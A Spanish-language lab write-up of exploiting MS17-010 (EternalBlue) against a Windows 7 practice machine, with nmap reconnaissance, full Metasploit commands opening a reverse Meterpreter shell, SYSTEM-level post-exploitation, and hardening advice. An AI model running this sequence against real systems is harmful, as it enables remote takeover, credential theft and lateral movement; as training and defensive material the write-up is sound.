[README.md](https://github.com/user-attachments/files/36619381/README.md)
# 🛡️ Write-up — MicroBug — MS17-010 / EternalBlue

Dec 20, 2026

## Introducción

Este write-up documenta la explotación de **MS17-010 (EternalBlue)**, una vulnerabilidad crítica de ejecución remota de código en el servicio SMBv1 de Windows, explotada originalmente por el grupo Equation y filtrada por Shadow Brokers en 2017 (la misma que usó el ransomware WannaCry).

| Campo | Valor |
| --- | --- |
| Máquina objetivo | MicroBug — 192.168.0.11 |
| Sistema operativo | Windows 7 Ultimate 7601 Service Pack 1 (workgroup: WORKGROUP) |
| Red | 192.168.0.0/24 (laboratorio local) |
| CVE | CVE-2017-0144 |
| Boletín | MS17-010 |
| Servicio vulnerable | SMBv1 (puerto 445) |

Objetivo: obtener ejecución remota de código y una shell con privilegios de `NT AUTHORITY\SYSTEM` en la máquina víctima, aprovechando un desbordamiento en el manejo de transacciones SMB.

## Reconocimiento (Nmap)

Antes de apuntar a un objetivo puntual, se descubren los hosts activos en la red local con un barrido sobre todo el segmento:

```
nmap -T4 -A -v 192.168.0.0/24
```

Entre los hosts detectados, uno llama la atención por tener el puerto 445 (SMB) abierto. Se repite el escaneo apuntando a esa IP específica para ver en detalle sus puertos y versiones:

```
nmap -T4 -A -v 192.168.0.11
```

Resultado:

```
Nmap scan report for 192.168.0.11
Host is up (0.00065s latency).
Not shown: 996 filtered tcp ports (no-response)
PORT     STATE SERVICE      VERSION
135/tcp  open  msrpc        Microsoft Windows RPC
139/tcp  open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds Windows 7 Ultimate 7601 Service Pack 1 microsoft-ds (workgroup: WORKGROUP)
5000/tcp open  tcpwrapped
```

El host **192.168.0.11** corre **Windows 7 Ultimate 7601 SP1**, con el puerto 445 (SMB) abierto y sin autenticación previa visible. Es un candidato directo a MS17-010, ya que Windows 7 SP1 sin el parche de marzo de 2017 es uno de los sistemas afectados por EternalBlue. El puerto 5000 reportado como `tcpwrapped` no es relevante para esta explotación.

## Enumeración de SMB

Antes de disparar el exploit, dentro del propio módulo de Metasploit ya seleccionado y con `RHOSTS` configurado, se usa el comando `check` para confirmar la vulnerabilidad sin explotarla todavía:

```
msf exploit(windows/smb/ms17_010_eternalblue) > check
[*] 192.168.0.11:445 - Using auxiliary/scanner/smb/smb_ms17_010 as check
[+] 192.168.0.11:445 - Host is likely VULNERABLE to MS17-010! - Windows 7 Ultimate 7601 Service Pack 1 x64 (64-bit)
[*] 192.168.0.11:445 - Scanned 1 of 1 hosts (100% complete)
[+] 192.168.0.11:445 - The target is vulnerable.
```

Esto confirma dos cosas clave antes de pasar a la explotación:

- El host **192.168.0.11** es efectivamente vulnerable a MS17-010.
- La arquitectura real es **x64 (64-bit)**, dato necesario para elegir el payload correcto (`windows/x64/meterpreter/reverse_tcp`, ya configurado por defecto).

## La vulnerabilidad: ¿por qué funciona?

MS17-010 agrupa varios bugs en la implementación del protocolo SMBv1 de Windows:

- **CVE-2017-0143 / 0144 / 0146**: corrupción de memoria al manejar peticiones de transacción SMB (`Trans2`) manipuladas, permitiendo sobrescribir estructuras del kernel.
- **EternalBlue** explota específicamente el manejo incorrecto de paquetes `SMB1_TRANS2_SECONDARY` dentro de la función `srv!SrvOs2FeaListSizeToNt`, logrando una corrupción de heap del kernel que deriva en ejecución de shellcode en **Ring 0** (modo kernel).
- El resultado práctico: un atacante remoto, sin autenticación previa, puede ejecutar código arbitrario con los máximos privilegios del sistema operativo.

Esto es lo que lo hace tan peligroso (y por qué WannaCry y NotPetya se propagaron tan rápido en 2017): no requiere interacción del usuario ni credenciales, solo que el puerto 445 esté expuesto y sin parchear.

## Explotación

Se usa el módulo de Metasploit `exploit/windows/smb/ms17_010_eternalblue` contra el objetivo:

```
msf > use exploit/windows/smb/ms17_010_eternalblue
[*] No payload configured, defaulting to windows/x64/meterpreter/reverse_tcp
msf exploit(windows/smb/ms17_010_eternalblue) > set RHOSTS 192.168.0.11
RHOSTS => 192.168.0.11
msf exploit(windows/smb/ms17_010_eternalblue) > set LHOST 192.168.0.12
LHOST => 192.168.0.12
msf exploit(windows/smb/ms17_010_eternalblue) > show options
```

- **RHOSTS**: `192.168.0.11` — la máquina víctima identificada en el reconocimiento.
- **LHOST**: `192.168.0.12` — la IP del atacante, donde Metasploit levanta el listener para recibir la conexión reversa.
- El payload por defecto ya quedó configurado como `windows/x64/meterpreter/reverse_tcp`, acorde a la arquitectura x64 del Windows 7 objetivo.

Con todo configurado, se ejecuta `run`:

```
msf exploit(windows/smb/ms17_010_eternalblue) > run
[*] Started reverse TCP handler on 192.168.0.12:4444
[*] 192.168.0.11:445 - Using auxiliary/scanner/smb/smb_ms17_010 as check
[+] 192.168.0.11:445 - Host is likely VULNERABLE to MS17-010! - Windows 7 Ultimate 7601 Service Pack 1 x64 (64-bit)
[*] 192.168.0.11:445 - Scanned 1 of 1 hosts (100% complete)
[+] 192.168.0.11:445 - The target is vulnerable.
[*] 192.168.0.11:445 - Connecting to target for exploitation.
[+] 192.168.0.11:445 - Connection established for exploitation.
[+] 192.168.0.11:445 - Target OS selected valid for OS indicated by SMB reply
[*] 192.168.0.11:445 - CORE raw buffer dump (38 bytes)
[+] 192.168.0.11:445 - Target arch selected valid for arch indicated by DCE/RPC reply
[*] 192.168.0.11:445 - Trying exploit with 12 Groom Allocations.
[*] 192.168.0.11:445 - Sending all but last fragment of exploit packet
[*] 192.168.0.11:445 - Starting non-paged pool grooming
[+] 192.168.0.11:445 - Sending SMBv2 buffers
[+] 192.168.0.11:445 - Closing SMBv1 connection creating free hole adjacent to SMBv2 buffer.
[*] 192.168.0.11:445 - Sending final SMBv2 buffers.
[*] 192.168.0.11:445 - Sending last fragment of exploit packet!
[*] 192.168.0.11:445 - Receiving response from exploit packet
[+] 192.168.0.11:445 - ETERNALBLUE overwrite completed successfully (0xC0000000D)!
[*] 192.168.0.11:445 - Sending egg to corrupted connection.
[*] 192.168.0.11:445 - Triggering free of corrupted buffer.
[*] Sending stage (262332 bytes) to 192.168.0.11
[*] Meterpreter session 1 opened (192.168.0.12:4444 -> 192.168.0.11:49157) at 2026-12-18 19:07:07 +0200
```

La secuencia de interés:

1. El exploit arma la conexión SMBv1 y realiza el *grooming* del pool no paginado del kernel (técnica para controlar la disposición de memoria antes de la corrupción).
2. **`ETERNALBLUE overwrite completed successfully`** confirma que la corrupción de memoria del kernel se logró.
3. Se envía el *egg* (el shellcode) y se dispara la liberación del buffer corrupto para ejecutarlo.
4. Metasploit entrega el stage del payload y abre la **sesión de Meterpreter 1**, con conexión reversa de `192.168.0.11:49157` hacia el handler en `192.168.0.12:4444`.

Esto confirma la explotación exitosa de EternalBlue contra el objetivo.

## Post-explotación

Con la sesión de Meterpreter abierta, se confirma el nivel de privilegios y se recolecta información del sistema comprometido:

```
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
meterpreter > sysinfo
Computer        : MARIO-PC
OS              : Windows 7 (6.1 Build 7601, Service Pack 1).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 2
Meterpreter     : x64/windows
```

`getuid` confirma que la ejecución de código logró privilegios de **`NT AUTHORITY\SYSTEM`** directamente, sin necesidad de una escalada de privilegios posterior (típico en EternalBlue, ya que el shellcode corre en modo kernel). `sysinfo` identifica el equipo como **MARIO-PC**, Windows 7 SP1 x64, en el grupo de trabajo `WORKGROUP`, con 2 usuarios con sesión iniciada.

Se abre además una shell de comandos nativa de Windows para navegar el sistema de archivos:

```
meterpreter > shell
Process 2608 created.
Channel 1 created.
Microsoft Windows [Version 6.1.7601]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.

C:\Windows\system32>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is D8E7-7E42

 Directory of C:\Windows\system32

12/18/2026  02:02 PM    <DIR>          .
12/18/2026  02:02 PM    <DIR>          ..
04/12/2011  12:17 AM    <DIR>          0409
11/20/2010  07:24 PM           158,720 aaclient.dll
11/20/2010  07:24 PM         3,745,792 accessibilitycpl.dll
...
```

Con la shell de `system32` activa como `SYSTEM`, queda abierto el acceso total al sistema de archivos: desde acá se podría navegar al escritorio del usuario (`C:\Users\<usuario>\Desktop`) para recolectar una flag de evidencia, volcar hashes con `hashdump`, o pivotar hacia otros hosts de la red.

## Hardening y lecciones aprendidas

**Hardening:**

- Instalar el parche oficial de Microsoft (boletín MS17-010, marzo 2017) — resuelve el bug de raíz.
- Deshabilitar SMBv1 por completo, ya que no es necesario en redes modernas: `Disable-WindowsOptionalFeature -Online -FeatureName SMB1Protocol` (PowerShell) o vía *Panel de control → Activar o desactivar características de Windows*.
- Restringir el acceso al puerto 445 desde el perímetro de red y segmentar la red interna, para que un equipo vulnerable no quede expuesto a toda la LAN.
- Monitorear tráfico SMB anómalo con un IDS/IPS que tenga firmas para EternalBlue/DoublePulsar.

**Lecciones aprendidas:**

Esta fue mi primera máquina completada (**MicroBug**), y me deja algunas cosas claras para las próximas:

- Un escaneo de reconocimiento bien hecho (barrido de subred + `nmap -A` al host puntual) ya me dio casi toda la información necesaria: sistema operativo, puertos abiertos y pista directa hacia la vulnerabilidad, antes de tocar ninguna herramienta de explotación.
- El flujo `check` → `run` de Metasploit es una buena costumbre a mantener: confirmar la vulnerabilidad antes de disparar el exploit evita intentos a ciegas (EternalBlue en particular puede colgar el servicio SMB si algo no coincide, como la arquitectura del payload).
- Ver en la salida del exploit términos como *grooming*, *ETERNALBLUE overwrite completed* o *corrupted buffer* fue un buen primer contacto con cómo se ve, a bajo nivel, una corrupción de memoria de kernel explotada con éxito — algo que antes solo había leído en teoría.
- Para un analista SOC, el valor de este ejercicio no es solo lograr la shell: es poder reconocer esta misma secuencia (handshake SMBv1 anómalo, tráfico hacia el puerto 445 seguido de una conexión saliente inesperada) si apareciera en logs o en una alerta real.
- Próximo paso para seguir practicando: repetir el flujo completo en una máquina distinta sin depender de Metasploit (por ejemplo con el exploit Python standalone de `worawit/MS17-010`), para entender mejor cada paso manual que Metasploit automatiza.
